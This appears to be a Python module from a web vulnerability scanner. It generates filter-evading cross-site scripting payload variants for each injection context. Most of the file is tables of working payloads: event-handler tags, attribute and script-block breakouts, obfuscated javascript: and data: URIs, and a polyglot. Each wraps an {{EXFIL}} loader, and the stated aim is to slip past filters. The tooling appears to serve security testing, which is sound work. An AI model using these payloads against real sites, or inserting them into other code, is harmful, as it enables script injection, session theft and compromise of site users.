"""Per-context payload mutation.

Takes the exploit template for a detected context and yields mutated
templates: the same confirmation core (the {{EXFIL}} loader) with a
different breakout, wrapper or terminator. The loader itself is never
rewritten — only the shape around it changes — so browser
confirmation (the window.__hk marker) still works for every mutation.

Why mutate: the raw payload is one fixed string. A filter that blocks
exactly that string, or exactly its breakout, still lets a
differently shaped payload through. Mutations vary the shape while
the executed code stays identical.

Mutations are deterministic (fixed order, no randomness) so scans are
reproducible, and they are deduped against the base template and each
other. The caller caps how many are tried per parameter
(MAX_MUTATIONS_PER_PARAM) to bound scan time.
"""
from typing import Optional

_MARKER = "{{EXFIL}}"

# JS string contexts. "{Q}" is the opening quote (" for js_string,
# ' for js_string_sq). The base payload is {Q};{{EXFIL}};// — these
# vary the terminator, the whitespace, or break out of the script
# block entirely. (An unclosed /* terminator is deliberately absent:
# an unterminated block comment is a syntax error that kills the
# whole script block, so the payload would never run.)
_JS_STRING_MUTATIONS = [
    ("term-nl", "{Q};{{EXFIL}};\n//"),
    ("term-block-closed", "{Q};{{EXFIL}};/*x*/"),
    ("term-nl-only", "{Q};{{EXFIL}};\n"),
    ("term-comment-x", "{Q};{{EXFIL}};//x"),
    ("term-void", "{Q};{{EXFIL}};void 0;//"),
    ("ws-after-semi", "{Q}; {{EXFIL}};//"),
    ("ws-before-comment", "{Q};{{EXFIL}}; //"),
    ("script-close", "</script><script>{{EXFIL}}</script>"),
]

_HTML_MUTATIONS = [
    ("svg-onload", '<svg onload="{{EXFIL}}">'),
    ("svg-slash-onload", '<svg/onload="{{EXFIL}}">'),
    ("details-toggle", '<details open ontoggle="{{EXFIL}}">'),
    ("details-slash", '<details/open/ontoggle="{{EXFIL}}">'),
    ("body-onload", '<body onload="{{EXFIL}}">'),
    ("input-focus", '<input autofocus onfocus="{{EXFIL}}">'),
    ("select-focus", '<select autofocus onfocus="{{EXFIL}}">'),
    ("video-source", '<video><source onerror="{{EXFIL}}">'),
    ("object-onerror", '<object data=x onerror="{{EXFIL}}">'),
    ("iframe-srcdoc", '<iframe srcdoc="<script>{{EXFIL}}</script>">'),
    ("math-script", '<math><mtext><script>{{EXFIL}}</script></mtext></math>'),
    ("svg-animate", '<svg><animate onbegin="{{EXFIL}}" attributeName=x dur=1s>'),
    ("svg-set", '<svg><set onbegin="{{EXFIL}}" attributeName=x>'),
    ("svg-foreignobject", '<svg><foreignObject><img src=x onerror="{{EXFIL}}"></foreignObject></svg>'),
    ("img-single-quote", "<img src=x onerror='{{EXFIL}}'>"),
    ("img-slash-sep", '<img/src=x onerror="{{EXFIL}}">'),
    ("img-tab-sep", '<img\tsrc=x\tonerror="{{EXFIL}}">'),
    ("img-no-space", '<img src=x onerror={{EXFIL}}>'),
    ("polyglot-locator", 'javascript:/*--></title></style></textarea></script></xmp><svg/onload="{{EXFIL}}">'),
]

_ATTR_DQ_MUTATIONS = [
    ("svg-onload", '"><svg onload="{{EXFIL}}">'),
    ("svg-slash", '"><svg/onload="{{EXFIL}}">'),
    ("details-toggle", '"><details open ontoggle="{{EXFIL}}">'),
    ("details-slash", '"><details/open/ontoggle="{{EXFIL}}">'),
    ("input-focus", '"><input autofocus onfocus="{{EXFIL}}">'),
    ("body-onload", '"><body onload="{{EXFIL}}">'),
    ("img-single-quote", '"><img src=x onerror=\'{{EXFIL}}\'>'),
    ("img-slash-sep", '"><img/src=x onerror="{{EXFIL}}">'),
    ("object-onerror", '"><object data=x onerror="{{EXFIL}}">'),
]

_ATTR_SQ_MUTATIONS = [
    ("svg-onload", "'><svg onload=\"{{EXFIL}}\">"),
    ("details-toggle", "'><details open ontoggle=\"{{EXFIL}}\">"),
    ("input-focus", "'><input autofocus onfocus=\"{{EXFIL}}\">"),
    ("img-double-quote", "'><img src=x onerror=\"{{EXFIL}}\">"),
    ("img-slash-sep", "'><img/src=x onerror=\"{{EXFIL}}\">"),
]

_JS_BLOCK_MUTATIONS = [
    ("case", "</ScRiPt><ScRiPt>{{EXFIL}}</ScRiPt>"),
    ("ws-close", "</script ><script >{{EXFIL}}</script >"),
    ("nl-close", "</script\n><script>{{EXFIL}}</script>"),
    ("comment-open", "<!--</script><script>{{EXFIL}}</script>"),
]

_HREF_MUTATIONS = [
    ("case", "JaVaScRiPt:{{EXFIL}}"),
    ("tab", "java\tscript:{{EXFIL}}"),
    ("nl", "java\nscript:{{EXFIL}}"),
    ("entity", "&#106;avascript:{{EXFIL}}"),
    ("leading-space", " javascript:{{EXFIL}}"),
    ("data-uri", "data:text/html,<script>{{EXFIL}}</script>"),
]

_SRC_MUTATIONS = [
    ("single-quote", "x' onerror='{{EXFIL}}"),
    ("onload", 'x" onload="{{EXFIL}}'),
    ("onmouseover", 'x" onmouseover="{{EXFIL}}'),
    ("focus", 'x" autofocus onfocus="{{EXFIL}}'),
]

_TABLES = {
    "html": _HTML_MUTATIONS,
    "attr_dq": _ATTR_DQ_MUTATIONS,
    "attr_sq": _ATTR_SQ_MUTATIONS,
    "js_block": _JS_BLOCK_MUTATIONS,
    "href": _HREF_MUTATIONS,
    "src": _SRC_MUTATIONS,
}


def mutate_templates(template: str, ctx: str,
                     limit: Optional[int] = None,
                     csp_info: Optional[dict] = None):
    """Return [(name, template)] mutated templates for ctx.

    Deterministic order (the table order), deduped against the base
    template and each other, capped at limit when given. Every
    returned template contains {{EXFIL}}. Unknown contexts yield [].

    csp_info (from scanner._analyse_csp) gates the mutations the
    policy provably blocks: when the CSP disallows inline scripts,
    the javascript: href mutations cannot execute, and when it
    disallows data: URIs, the data:text/html mutation cannot. No
    policy (csp_info None) means no gating.
    """
    if ctx in ("js_string", "js_string_sq"):
        q = '"' if ctx == "js_string" else "'"
        table = [(n, t.replace("{Q}", q))
                 for n, t in _JS_STRING_MUTATIONS]
    elif ctx == "href" and csp_info is not None:
        table = []
        for n, t in _HREF_MUTATIONS:
            if n == "data-uri" and not csp_info.get("allows_data", True):
                continue
            if n != "data-uri" and not csp_info.get("allows_inline", True):
                continue
            table.append((n, t))
    else:
        table = _TABLES.get(ctx, [])
    if limit is not None and limit <= 0:
        return []
    seen = {template}
    out = []
    for name, t in table:
        if not t or _MARKER not in t:
            continue
        if t in seen:
            continue
        seen.add(t)
        out.append((name, t))
        if limit is not None and len(out) >= limit:
            break
    return out
